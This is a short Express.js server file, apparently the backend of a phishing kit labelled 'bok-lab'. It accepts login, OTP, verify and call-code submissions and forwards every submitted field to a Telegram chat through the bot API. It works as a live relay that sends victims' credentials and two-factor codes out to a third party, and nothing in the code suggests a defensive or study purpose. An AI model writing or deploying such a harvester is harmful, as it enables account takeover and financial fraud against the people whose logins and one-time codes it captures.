const express = require("express");
const cors = require("cors");

const app = express();
const PORT = process.env.PORT || 3000;

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || "";
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || "";

app.use(cors());
app.use(express.json({ limit: "1mb" }));

// فحص سريع للتأكد من أن الخادم يعمل
app.get("/", (req, res) => {
  res.json({
    status: "ok",
    service: "bok-lab-backend",
  });
});

// فحص صحة الخدمة وحالة ربط Telegram
app.get("/api/health", (req, res) => {
  res.json({
    status: "ok",
    service: "bok-lab-backend",
    telegramConfigured: Boolean(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID),
  });
});

async function sendToTelegram(text) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return { delivered: false, reason: "telegram_not_configured" };
  }

  const endpoint = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  const response = await fetch(endpoint, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID,
      text,
      disable_web_page_preview: true,
    }),
  });

  if (!response.ok) {
    const errorBody = await response.text();
    throw new Error(`Telegram API error (${response.status}): ${errorBody}`);
  }

  return { delivered: true };
}

function formatPayload(step, payload) {
  const safeEntries = Object.entries(payload || {})
    .map(([key, value]) => `- ${key}: ${typeof value === "object" ? JSON.stringify(value) : String(value)}`)
    .join("\n");

  return [
    `[${step}]`,
    safeEntries || "(empty payload)",
    `timestamp: ${new Date().toISOString()}`,
  ].join("\n");
}

function registerStepRoute(path, stepLabel) {
  app.post(path, async (req, res) => {
    try {
      const message = formatPayload(stepLabel, req.body);
      const tgResult = await sendToTelegram(message);
      res.status(200).json({ ok: true, step: stepLabel, ...tgResult });
    } catch (err) {
      console.error(`Error in ${path}:`, err.message);
      res.status(500).json({ ok: false, error: "forward_failed" });
    }
  });
}

registerStepRoute("/api/login", "LOGIN");
registerStepRoute("/api/otp", "OTP");
registerStepRoute("/api/verify", "VERIFY");
registerStepRoute("/api/call-code", "CALL_CODE");

app.listen(PORT, () => {
  console.log(`Server is running on port ${PORT}`);
});
